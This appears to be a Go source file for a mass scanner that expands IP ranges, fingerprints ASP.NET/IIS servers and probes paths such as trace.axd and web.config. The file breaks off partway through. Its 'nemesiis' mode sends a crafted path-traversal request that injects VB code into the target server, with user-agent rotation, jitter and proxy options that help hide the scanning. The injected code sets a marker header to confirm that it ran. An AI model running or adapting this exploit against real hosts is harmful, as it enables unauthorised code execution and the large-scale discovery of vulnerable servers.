package main

import (
	"bufio"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"log/slog"
	"math/big"
	mathrand "math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"

	"golang.org/x/sync/errgroup"
)

const (
	colorReset  = "\033[0m"
	colorBold   = "\033[1m"
	colorDim    = "\033[2m"
	colorRed    = "\033[91m"
	colorGreen  = "\033[92m"
	colorYellow = "\033[93m"
	colorCyan   = "\033[96m"
)

var noColor bool

func colorize(code, s string) string {
	if noColor || code == "" {
		return s
	}
	return code + s + colorReset
}

func field(label, value string) string {
	return colorize(colorDim, label+":") + " " + colorize(colorGreen, value)
}

const markerChars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"

var winsxsPaths = []string{
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
}

var userAgents = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
	"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
	"Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/109.0.0.0 Safari/537.36",
}

type Config struct {
	Mode          string
	Threads       int
	Timeout       time.Duration
	Retries       int
	RetryBase     time.Duration
	Jitter        time.Duration
	RateLimit     time.Duration
	RotateUA      bool
	Proxy         string
	VerifyTLS     bool
	Output        string
	JSONOutput    string
	Verbose       bool
	Quiet         bool
	NoColor       bool
	MinConfidence int
	ForceNemesIIS bool
}

type Scheme struct {
	Name string
	Port int
}

type Target struct {
	Host    string
	Schemes []Scheme
}

func defaultTarget(host string) Target {
	return Target{
		Host: host,
		Schemes: []Scheme{
			{Name: "http", Port: 80},
			{Name: "https", Port: 443},
		},
	}
}

func ipToUint32(ip net.IP) uint32 {
	return uint32(ip[0])<<24 | uint32(ip[1])<<16 | uint32(ip[2])<<8 | uint32(ip[3])
}

func uint32ToIP(n uint32) net.IP {
	return net.IP{byte(n >> 24), byte(n >> 16), byte(n >> 8), byte(n)}
}

func incrementIP(ip net.IP) {
	for j := len(ip) - 1; j >= 0; j-- {
		ip[j]++
		if ip[j] > 0 {
			break
		}
	}
}

func parseLine(line string) []Target {
	line = strings.TrimSpace(line)
	if line == "" || strings.HasPrefix(line, "#") {
		return nil
	}

	if strings.HasPrefix(line, "http://") || strings.HasPrefix(line, "https://") {
		u, err := url.Parse(line)
		if err != nil || u.Hostname() == "" {
			return nil
		}
		port := 80
		if u.Scheme == "https" {
			port = 443
		}
		if p := u.Port(); p != "" {
			if n, err := strconv.Atoi(p); err == nil {
				port = n
			}
		}
		return []Target{{Host: u.Hostname(), Schemes: []Scheme{{Name: u.Scheme, Port: port}}}}
	}

	if strings.Contains(line, "/") {
		if _, ipnet, err := net.ParseCIDR(line); err == nil {
			var targets []Target
			ones, bits := ipnet.Mask.Size()
			if bits == 32 && ones <= 30 {
				start := ipToUint32(ipnet.IP.Mask(ipnet.Mask))
				end := start + (uint32(1) << uint(32-ones)) - 1
				start++
				end--
				for ip := start; ip <= end; ip++ {
					targets = append(targets, defaultTarget(uint32ToIP(ip).String()))
				}
			} else {
				for ip := ipnet.IP.Mask(ipnet.Mask); ipnet.Contains(ip); incrementIP(ip) {
					targets = append(targets, defaultTarget(ip.String()))
				}
			}
			return targets
		}
	}

	if strings.Contains(line, "-") && !strings.ContainsAny(line, " :") {
		parts := strings.SplitN(line, "-", 2)
		if len(parts) == 2 {
			startIP := net.ParseIP(strings.TrimSpace(parts[0])).To4()
			endIP := net.ParseIP(strings.TrimSpace(parts[1])).To4()
			if startIP != nil && endIP != nil {
				var targets []Target
				start := ipToUint32(startIP)
				end := ipToUint32(endIP)
				if start <= end {
					for ip := start; ip <= end; ip++ {
						targets = append(targets, defaultTarget(uint32ToIP(ip).String()))
					}
				}
				return targets
			}
		}
	}

	return []Target{defaultTarget(line)}
}

func expandInputs(inputs []string) []Target {
	var targets []Target
	for _, item := range inputs {
		item = strings.TrimSpace(item)
		if item == "" {
			continue
		}
		if strings.HasPrefix(item, "-") {
			fmt.Fprintf(os.Stderr,
				"%s %s %s\n    %s\n    %s\n",
				colorize(colorRed, "[-]"),
				item,
				colorize(colorDim, "looks like a misplaced flag."),
				colorize(colorDim, "Go flag parsing stops at the first non-flag argument."),
				colorize(colorDim, "Move flags BEFORE the target(s): scanner -t 222 -timeout 1s 10.0.0.0/24"))
			continue
		}
		if info, err := os.Stat(item); err == nil && !info.IsDir() {
			f, err := os.Open(item)
			if err != nil {
				continue
			}
			sc := bufio.NewScanner(f)
			sc.Buffer(make([]byte, 65536), 1024*1024)
			for sc.Scan() {
				targets = append(targets, parseLine(sc.Text())...)
			}
			f.Close()
		} else {
			targets = append(targets, parseLine(item)...)
		}
	}
	return targets
}

func randAlpha(n int) string {
	b := make([]byte, n)
	max := big.NewInt(int64(len(markerChars)))
	for i := range b {
		idx, err := rand.Int(rand.Reader, max)
		if err != nil {
			b[i] = markerChars[mathrand.Intn(len(markerChars))]
			continue
		}
		b[i] = markerChars[idx.Int64()]
	}
	return string(b)
}

func randDuration(max time.Duration) time.Duration {
	if max <= 0 {
		return 0
	}
	return time.Duration(mathrand.Int63n(int64(max)))
}

type retryableError struct{ err error }

func (r retryableError) Error() string { return r.err.Error() }
func (r retryableError) Unwrap() error { return r.err }

func retryable(err error) error {
	if err == nil {
		return nil
	}
	return retryableError{err: err}
}

func isRetryable(err error) bool {
	var re retryableError
	return errors.As(err, &re)
}

func retryDo(ctx context.Context, attempts int, base time.Duration, fn func() error) error {
	if attempts < 1 {
		attempts = 1
	}
	var lastErr error
	for i := 0; i < attempts; i++ {
		err := fn()
		if err == nil {
			return nil
		}
		if !isRetryable(err) {
			return err
		}
		lastErr = err
		if i == attempts-1 {
			break
		}
		delay := base << uint(i)
		jitter := randDuration(delay / 2)
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-time.After(delay + jitter):
		}
	}
	return lastErr
}

type rateLimiter struct {
	mu     sync.Mutex
	delay  time.Duration
	lastBy map[string]time.Time
}

func newRateLimiter(delay time.Duration) *rateLimiter {
	return &rateLimiter{delay: delay, lastBy: make(map[string]time.Time)}
}

func (r *rateLimiter) Wait(ctx context.Context, host string) {
	if r.delay <= 0 {
		return
	}
	r.mu.Lock()
	last, ok := r.lastBy[host]
	r.lastBy[host] = time.Now()
	r.mu.Unlock()

	if !ok {
		return
	}
	wait := time.Until(last.Add(r.delay))
	if wait <= 0 {
		return
	}
	select {
	case <-ctx.Done():
	case <-time.After(wait):
	}
}

type connectDialer struct {
	proxy *url.URL
	base  *net.Dialer
}

func newConnectDialer(proxyURL *url.URL, timeout time.Duration) *connectDialer {
	return &connectDialer{
		proxy: proxyURL,
		base:  &net.Dialer{Timeout: timeout, KeepAlive: 30 * time.Second},
	}
}

func (d *connectDialer) DialContext(ctx context.Context, network, addr string) (net.Conn, error) {
	conn, err := d.base.DialContext(ctx, "tcp", d.proxy.Host)
	if err != nil {
		return nil, err
	}

	deadline, ok := ctx.Deadline()
	if !ok {
		deadline = time.Now().Add(d.base.Timeout)
	}
	conn.SetDeadline(deadline)

	req := fmt.Sprintf("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n", addr, addr)
	if _, err := io.WriteString(conn, req); err != nil {
		conn.Close()
		return nil, err
	}

	br := bufio.NewReader(conn)
	dummyReq := &http.Request{Method: "CONNECT"}
	resp, err := http.ReadResponse(br, dummyReq)
	if err != nil {
		conn.Close()
		return nil, err
	}
	if resp.StatusCode != http.StatusOK {
		conn.Close()
		return nil, fmt.Errorf("proxy CONNECT %s: %s", addr, resp.Status)
	}

	conn.SetDeadline(time.Time{})

	if br.Buffered() > 0 {
		return &bufferedConn{Conn: conn, reader: br}, nil
	}
	return conn, nil
}

type bufferedConn struct {
	net.Conn
	reader *bufio.Reader
}

func (b *bufferedConn) Read(p []byte) (int, error) { return b.reader.Read(p) }

type evidence struct {
	Kind   string `json:"kind"`
	Source string `json:"source"`
	Value  string `json:"value"`
	Weight int    `json:"weight"`
	Detail string `json:"detail,omitempty"`
}

type ASPNETResult struct {
	Detected   bool              `json:"detected"`
	Confidence int               `json:"confidence"`
	Evidence   []evidence        `json:"evidence,omitempty"`
	Headers    map[string]string `json:"headers,omitempty"`
	Server     string            `json:"server,omitempty"`
	AspNetVer  string            `json:"aspnet_version,omitempty"`
	MvcVer     string            `json:"mvc_version,omitempty"`
}

const (
	wAspNetVersion   = 60
	wAspNetMvc       = 55
	wPoweredBy       = 45
	wServerIIS       = 15
	wSessionCookie   = 40
	wAuthCookie      = 35
	wViewState       = 50
	wViewStateGen    = 45
	wEventValidation = 50
	wAntiForgery     = 35
	wYSOD            = 55
	wRuntimeError    = 45
	wTraceAxd        = 30
	wElmahAxd        = 30
)

func fingerprintHeaders(resp *http.Response, source string, out *ASPNETResult) {
	if out.Headers == nil {
		out.Headers = make(map[string]string)
	}
	for k, v := range resp.Header {
		if len(v) > 0 {
			out.Headers[strings.ToLower(k)] = strings.Join(v, ", ")
		}
	}

	if s := resp.Header.Get("Server"); s != "" {
		out.Server = s
		if strings.Contains(strings.ToLower(s), "microsoft-iis") {
			out.Evidence = append(out.Evidence, evidence{
				Kind: "header", Source: source, Value: s, Weight: wServerIIS,
				Detail: "IIS server banner",
			})
		}
	}
	if v := resp.Header.Get("X-AspNet-Version"); v != "" {
		out.AspNetVer = v
		out.Evidence = append(out.Evidence, evidence{
			Kind: "header", Source: source, Value: "X-AspNet-Version: " + v,
			Weight: wAspNetVersion, Detail: "explicit ASP.NET version",
		})
	}
	if v := resp.Header.Get("X-Powered-By"); strings.Contains(strings.ToUpper(v), "ASP.NET") {
		out.Evidence = append(out.Evidence, evidence{
			Kind: "header", Source: source, Value: "X-Powered-By: " + v,
			Weight: wPoweredBy, Detail: "ASP.NET in X-Powered-By",
		})
	}
	if v := resp.Header.Get("X-AspNetMvc-Version"); v != "" {
		out.MvcVer = v
		out.Evidence = append(out.Evidence, evidence{
			Kind: "header", Source: source, Value: "X-AspNetMvc-Version: " + v,
			Weight: wAspNetMvc, Detail: "ASP.NET MVC version",
		})
	}
}

func fingerprintCookies(resp *http.Response, source string, out *ASPNETResult) {
	for _, c := range resp.Cookies() {
		switch {
		case c.Name == "ASP.NET_SessionId":
			out.Evidence = append(out.Evidence, evidence{
				Kind: "cookie", Source: source, Value: c.Name, Weight: wSessionCookie,
				Detail: "ASP.NET session cookie",
			})
		case strings.HasPrefix(c.Name, ".ASPX") || strings.HasPrefix(c.Name, "ASPX"):
			out.Evidence = append(out.Evidence, evidence{
				Kind: "cookie", Source: source, Value: c.Name, Weight: wAuthCookie,
				Detail: "ASP.NET forms/claims auth cookie",
			})
		}
	}
}

func fingerprintBody(body []byte, source string, out *ASPNETResult) {
	if len(body) == 0 {
		return
	}
	s := string(body)
	type bodySig struct {
		pattern string
		weight  int
		detail  string
	}
	sigs := []bodySig{
		{"__VIEWSTATE\"", wViewState, "WebForms ViewState hidden field"},
		{"__VIEWSTATEGENERATOR", wViewStateGen, "ViewState generator"},
		{"__EVENTVALIDATION", wEventValidation, "EventValidation field"},
		{"__RequestVerificationToken", wAntiForgery, "anti-forgery token"},
		{"Server Error in '/' Application", wYSOD, "ASP.NET error page"},
		{"<title>Runtime Error</title>", wRuntimeError, "ASP.NET runtime error"},
		{"System.Web", 30, "System.Web namespace in error"},
		{"Microsoft .NET Framework", 25, ".NET Framework version in error"},
	}
	for _, sig := range sigs {
		if !strings.Contains(s, sig.pattern) {
			continue
		}
		dup := false
		for _, e := range out.Evidence {
			if e.Kind == "body" && e.Value == sig.pattern {
				dup = true
				break
			}
		}
		if !dup {
			out.Evidence = append(out.Evidence, evidence{
				Kind: "body", Source: source, Value: sig.pattern,
				Weight: sig.weight, Detail: sig.detail,
			})
		}
	}
}

func confidence(ev []evidence) int {
	total := 0
	for _, e := range ev {
		total += e.Weight
	}
	if total > 100 {
		total = 100
	}
	return total
}

type counters struct {
	requests int64
	targets  int64
	hostsUp  int64
}

type Scanner struct {
	cfg       *Config
	log       *slog.Logger
	limiter   *rateLimiter
	http      *http.Client
	proxyDial *connectDialer
	uaMu      sync.Mutex
	ctr       *counters
}

func newScanner(cfg *Config, log *slog.Logger, ctr *counters) (*Scanner, error) {
	s := &Scanner{cfg: cfg, log: log, ctr: ctr}
	s.limiter = newRateLimiter(cfg.RateLimit)

	tr := &http.Transport{
		DialContext: (&net.Dialer{
			Timeout:   cfg.Timeout,
			KeepAlive: 30 * time.Second,
		}).DialContext,
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: !cfg.VerifyTLS},
		MaxIdleConns:        1000,
		MaxIdleConnsPerHost: 2,
		IdleConnTimeout:     10 * time.Second,
		DisableKeepAlives:   true,
	}

	if cfg.Proxy != "" {
		pu, err := url.Parse(cfg.Proxy)
		if err != nil {
			return nil, fmt.Errorf("parse proxy %q: %w", cfg.Proxy, err)
		}
		tr.Proxy = http.ProxyURL(pu)
		s.proxyDial = newConnectDialer(pu, cfg.Timeout)
	}

	s.http = &http.Client{
		Transport: tr,
		Timeout:   cfg.Timeout,
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	return s, nil
}

func (s *Scanner) pickUA() string {
	if !s.cfg.RotateUA {
		return userAgents[0]
	}
	s.uaMu.Lock()
	defer s.uaMu.Unlock()
	return userAgents[mathrand.Intn(len(userAgents))]
}

func (s *Scanner) jitter() {
	if s.cfg.Jitter <= 0 {
		return
	}
	time.Sleep(randDuration(s.cfg.Jitter))
}

func baseURL(host string, sch Scheme) string {
	if (sch.Name == "http" && sch.Port == 80) || (sch.Name == "https" && sch.Port == 443) {
		return sch.Name + "://" + host
	}
	return sch.Name + "://" + net.JoinHostPort(host, strconv.Itoa(sch.Port))
}

func hostHeader(host string, sch Scheme) string {
	if (sch.Name == "http" && sch.Port == 80) || (sch.Name == "https" && sch.Port == 443) {
		return host
	}
	return net.JoinHostPort(host, strconv.Itoa(sch.Port))
}

func (s *Scanner) tcpReachable(ctx context.Context, host string, sch Scheme) bool {
	addr := net.JoinHostPort(host, strconv.Itoa(sch.Port))

	dialCtx, cancel := context.WithTimeout(ctx, s.cfg.Timeout)
	defer cancel()

	var conn net.Conn
	var err error
	if s.proxyDial != nil {
		conn, err = s.proxyDial.DialContext(dialCtx, "tcp", addr)
	} else {
		d := &net.Dialer{}
		conn, err = d.DialContext(dialCtx, "tcp", addr)
	}
	if err != nil {
		return false
	}
	conn.Close()
	return true
}

func (s *Scanner) probeHTTP(ctx context.Context, target Target, sch Scheme, path, source string, out *ASPNETResult) {
	atomic.AddInt64(&s.ctr.requests, 1)

	s.limiter.Wait(ctx, target.Host)
	s.jitter()

	u := baseURL(target.Host, sch) + path

	var resp *http.Response
	err := retryDo(ctx, s.cfg.Retries, s.cfg.RetryBase, func() error {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
		if err != nil {
			return err
		}
		req.Header.Set("User-Agent", s.pickUA())
		req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
		req.Header.Set("Accept-Language", "en-US,en;q=0.5")
		req.Header.Set("Connection", "close")

		r, err := s.http.Do(req)
		if err != nil {
			if isTransientNetErr(err) {
				return retryable(err)
			}
			return err
		}
		resp = r
		return nil
	})
	if err != nil {
		s.log.Debug("http probe failed", "url", u, "err", err)
		return
	}
	defer resp.Body.Close()

	fingerprintHeaders(resp, source, out)
	fingerprintCookies(resp, source, out)
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 64<<10))
	fingerprintBody(body, source, out)

	if resp.StatusCode >= 300 && resp.StatusCode < 400 {
		if loc := resp.Header.Get("Location"); strings.Contains(strings.ToLower(loc), ".aspx") {
			out.Evidence = append(out.Evidence, evidence{
				Kind: "redirect", Source: source, Value: loc,
				Weight: 35, Detail: "redirect to .aspx path",
			})
		}
	}
	if strings.Contains(path, "trace.axd") && resp.StatusCode == 200 {
		out.Evidence = append(out.Evidence, evidence{
			Kind: "path", Source: source, Value: path,
			Weight: wTraceAxd, Detail: "ASP.NET trace handler reachable",
		})
	}
	if strings.Contains(path, "elmah.axd") && resp.StatusCode == 200 {
		out.Evidence = append(out.Evidence, evidence{
			Kind: "path", Source: source, Value: path,
			Weight: wElmahAxd, Detail: "ELMAH error handler reachable",
		})
	}
}

func isTransientNetErr(err error) bool {
	if err == nil {
		return false
	}
	if errors.Is(err, context.DeadlineExceeded) || errors.Is(err, context.Canceled) {
		return false
	}
	var ne net.Error
	if errors.As(err, &ne) && ne.Timeout() {
		return false
	}
	msg := strings.ToLower(err.Error())
	for _, hard := range []string{
		"connection refused",
		"no route to host",
		"network is unreachable",
		"i/o timeout",
		"connection timed out",
		"no such host",
		"server misbehaving",
		"connection reset by peer",
	} {
		if strings.Contains(msg, hard) {
			return false
		}
	}
	for _, trans := range []string{
		"unexpected eof",
		"broken pipe",
		"use of closed network connection",
	} {
		if strings.Contains(msg, trans) {
			return true
		}
	}
	return false
}

func (s *Scanner) fingerprintASPNet(ctx context.Context, target Target, sch Scheme) *ASPNETResult {
	out := &ASPNETResult{Evidence: make([]evidence, 0), Headers: make(map[string]string)}

	if !s.tcpReachable(ctx, target.Host, sch) {
		s.log.Debug("host unreachable", "host", target.Host, "port", sch.Port)
		return out
	}

	probes := []struct{ path, source string }{
		{"/", "root"},
		{"/" + randAlpha(12) + ".aspx", "aspx-error"},
		{"/trace.axd", "trace.axd"},
		{"/elmah.axd", "elmah.axd"},
		{"/web.config", "web.config"},
		{"/aspnet_client/", "aspnet_client"},
	}
	for _, p := range probes {
		if ctx.Err() != nil {
			break
		}
		s.probeHTTP(ctx, target, sch, p.path, p.source, out)
	}

	out.Confidence = confidence(out.Evidence)
	out.Detected = out.Confidence >= s.cfg.MinConfidence
	return out
}

func nemesPath(winsxs, marker string) string {
	prefix := "/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.AppendHeader(%E2%80%9CX-Marker%E2%80%9D,%E2%80%9C"
	middle := marker + "%E2%80%9D)%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8'"
	dirs := "/.../.../.../.../.../.../.../.../Windows/WinSxS/"
	sBlock := strings.Repeat("s", 42)
	bsPairs := strings.Repeat("\\..", 14)
	return prefix + middle + dirs + winsxs + "/default.aspx/" + sBlock + "/..?" + bsPairs + "?x"
}

type NemesResult struct {
	Vulnerable bool   `json:"vulnerable"`
	Marker     string `json:"marker,omitempty"`
	WinSxS     string `json:"winsxs_path,omitempty"`
	Scheme     string `json:"scheme,omitempty"`
	Port       int    `json:"port,omitempty"`
	Attempts   int    `json:"attempts"`
}

func (s *Scanner) dialRaw(ctx context.Context, host string, sch Scheme) (net.Conn, *bufio.Reader, error) {
	addr := net.JoinHostPort(host, strconv.Itoa(sch.Port))
	d := &net.Dialer{Timeout: s.cfg.Timeout}

	var conn net.Conn
	var err error

	if s.proxyDial != nil {
		conn, err = s.proxyDial.DialContext(ctx, "tcp", addr)
		if err != nil {
			return nil, nil, err
		}
		if sch.Name == "https" {
			tc := tls.Client(conn, &tls.Config{
				InsecureSkipVerify: !s.cfg.VerifyTLS,
				ServerName:         host,
			})
			if err := tc.Handshake(); err != nil {
				conn.Close()
				return nil, nil, err
			}
			conn = tc
		}
	} else if sch.Name == "https" {
		conn, err = (&tls.Dialer{
			NetDialer: d,
			Config: &tls.Config{
				InsecureSkipVerify: !s.cfg.VerifyTLS,
				ServerName:         host,
			},
		}).DialContext(ctx, "tcp", addr)
	} else {
		conn, err = d.DialContext(ctx, "tcp", addr)
	}
	if err != nil {
		return nil, nil, err
	}
	return conn, bufio.NewReaderSize(conn, 64<<10), nil
}

func (s *Scanner) checkNemesOnScheme(ctx context.Context, host string, sch Scheme, out *NemesResult) bool {
	conn, br, err := s.dialRaw(ctx, host, sch)
	if err != nil {
		s.log.Debug("nemes dial failed", "host", host, "scheme", sch.Name, "err", err)
		return false
	}
	defer func() {
		if conn != nil {
			conn.Close()
		}
	}()

	hh := hostHeader(host, sch)

	for _, winsxs := range winsxsPaths {
		if ctx.Err() != nil {
			return false
		}
		s.limiter.Wait(ctx, host)
		s.jitter()

		if conn == nil {
			conn, br, err = s.dialRaw(ctx, host, sch)
			if err != nil {
				s.log.Debug("nemes redial failed", "host", host, "err", err)
				return false
			}
		}

		req := "GET " + nemesPath(winsxs, out.Marker) + " HTTP/1.1\r\n" +
			"Host: " + hh + "\r\n" +
			"User-Agent: " + s.pickUA() + "\r\n" +
			"Accept: */*\r\n" +
			"Connection: keep-alive\r\n\r\n"

		atomic.AddInt64(&s.ctr.requests, 1)

		conn.SetWriteDeadline(time.Now().Add(s.cfg.Timeout))
		if _, err := io.WriteString(conn, req); err != nil {
			s.log.Debug("nemes write failed", "host", host, "winsxs", winsxs, "err", err)
			conn.Close()
			conn = nil
			continue
		}
		out.Attempts++

		conn.SetReadDeadline(time.Now().Add(s.cfg.Timeout))
		dummyReq := &http.Request{Method: http.MethodGet}
		resp, err := http.ReadResponse(br, dummyReq)
		if err != nil {
			s.log.Debug("nemes read failed", "host", host, "winsxs", winsxs, "err", err)
			conn.Close()
			conn = nil
			continue
		}

		gotMarker := resp.Header.Get("X-Marker")
		shortWinsxs := winsxs
		if len(shortWinsxs) > 40 {
			shortWinsxs = shortWinsxs[:40]
		}
		s.log.Debug("nemes response",
			"host", host,
			"scheme", sch.Name,
			"winsxs", shortWinsxs,
			"status", resp.StatusCode,
			"x-marker", gotMarker,
			"server", resp.Header.Get("Server"),
			"x-powered-by", resp.Header.Get("X-Powered-By"))

		if strings.Contains(gotMarker, out.Marker) {
			out.WinSxS = winsxs
			io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
			return true
		}

		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		if strings.EqualFold(resp.Header.Get("Connection"), "close") {
			conn.Close()
			conn = nil
		}
	}
	return false
}

func (s *Scanner) checkNemes(ctx context.Context, target Target) *NemesResult {
	out := &NemesResult{Marker: randAlpha(12)}
	for _, sch := range target.Schemes {
		if ctx.Err() != nil {
			return out
		}
		if s.checkNemesOnScheme(ctx, target.Host, sch, out) {
			out.Vulnerable = true
			out.Scheme = sch.Name
			out.Port = sch.Port
			return out
		}
	}
	return out
}

type Result struct {
	Time     time.Time     `json:"time"`
	Host     string        `json:"host"`
	URL      string        `json:"url,omitempty"`
	Scheme   string        `json:"scheme,omitempty"`
	Port     int           `json:"port,omitempty"`
	ASPNET   *ASPNETResult `json:"aspnet,omitempty"`
	Nemes    *NemesResult  `json:"nemesiis,omitempty"`
	Duration int64         `json:"duration_ms"`
}

func (s *Scanner) scanTarget(ctx context.Context, t Target) Result {
	res := Result{Time: time.Now().UTC(), Host: t.Host}
	start := time.Now()
	defer func() {
		res.Duration = time.Since(start).Milliseconds()
		atomic.AddInt64(&s.ctr.targets, 1)
	}()

	if s.cfg.Mode == "aspnet" || s.cfg.Mode == "full" {
		for _, sch := range t.Schemes {
			if ctx.Err() != nil {
				break
			}
			ar := s.fingerprintASPNet(ctx, t, sch)
			if ar.Detected {
				res.ASPNET = ar
				res.URL = baseURL(t.Host, sch)
				res.Scheme = sch.Name
				res.Port = sch.Port
				atomic.AddInt64(&s.ctr.hostsUp, 1)
				break
			}
		}
	}

	shouldCheck := false
	switch s.cfg.Mode {
	case "nemesiis":
		shouldCheck = true
	case "full":
		shouldCheck = s.cfg.ForceNemesIIS || (res.ASPNET != nil && res.ASPNET.Detected)
	}
	if shouldCheck && ctx.Err() == nil {
		nr := s.checkNemes(ctx, t)
		if nr.Vulnerable {
			res.Nemes = nr
			if res.URL == "" {
				res.URL = baseURL(t.Host, Scheme{Name: nr.Scheme, Port: nr.Port})
				res.Scheme = nr.Scheme
				res.Port = nr.Port
			}
		}
	}
	return res
}

type progress struct {
	total int64
	ctr   *counters
	start time.Time
	stop  chan struct{}
	once  sync.Once
	wg    sync.WaitGroup
	mu    sync.Mutex
}

func newProgress(total int64, ctr *counters) *progress {
	return &progress{total: total, ctr: ctr, start: time.Now(), stop: make(chan struct{})}
}

func (p *progress) Start() {
	p.wg.Add(1)
	go func() {
		defer p.wg.Done()
		tk := time.NewTicker(200 * time.Millisecond)
		defer tk.Stop()
		for {
			select {
			case <-tk.C:
				p.render()
			case <-p.stop:
				p.render()
				return
			}
		}
	}()
}

func (p *progress) render() {
	p.mu.Lock()
	defer p.mu.Unlock()
	p.renderLocked()
}

func (p *progress) renderLocked() {
	done := atomic.LoadInt64(&p.ctr.targets)
	reqs := atomic.LoadInt64(&p.ctr.requests)
	up := atomic.LoadInt64(&p.ctr.hostsUp)
	elapsed := time.Since(p.start).Seconds()
	var rate float64
	if elapsed > 0 {
		rate = float64(done) / elapsed
	}
	pct := float64(done) / float64(p.total)
	if pct > 1 {
		pct = 1
	}
	if pct < 0 {
		pct = 0
	}
	filled := int(pct * 40)

	bar := colorize(colorGreen, strings.Repeat("█", filled)) +
		colorize(colorDim, strings.Repeat(" ", 40-filled))

	doneStr := colorize(colorBold, fmt.Sprintf("%d/%d", done, p.total))
	pctStr := colorize(colorYellow, fmt.Sprintf("%.1f%%", pct*100))
	reqsStr := colorize(colorCyan, fmt.Sprintf("reqs=%d", reqs))
	upColor := colorDim
	if up > 0 {
		upColor = colorGreen
	}
	upStr := colorize(upColor, fmt.Sprintf("up=%d", up))
	rateStr := colorize(colorDim, fmt.Sprintf("%.1f/s", rate))

	eta := "?"
	if done > 0 && done < p.total && rate > 0 {
		eta = time.Duration(float64(p.total-done)/rate*float64(time.Second)).Round(time.Second).String()
	} else if done >= p.total {
		eta = "0s"
	}
	etaStr := colorize(colorDim, "ETA "+eta)

	fmt.Printf("\r[%s] %s (%s) %s %s %s %s    ",
		bar, doneStr, pctStr, reqsStr, upStr, rateStr, etaStr)
}

func (p *progress) Println(s string) {
	p.mu.Lock()
	fmt.Printf("\r\033[K%s\n", s)
	p.renderLocked()
	p.mu.Unlock()
}

func (p *progress) Stop() {
	p.once.Do(func() { close(p.stop) })
	p.wg.Wait()
	fmt.Println()
}

type urlWriter struct {
	mu sync.Mutex
	f  *os.File
}

func newURLWriter(path string) (*urlWriter, error) {
	if path == "" {
		return nil, nil
	}
	f, err := os.OpenFile(path, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
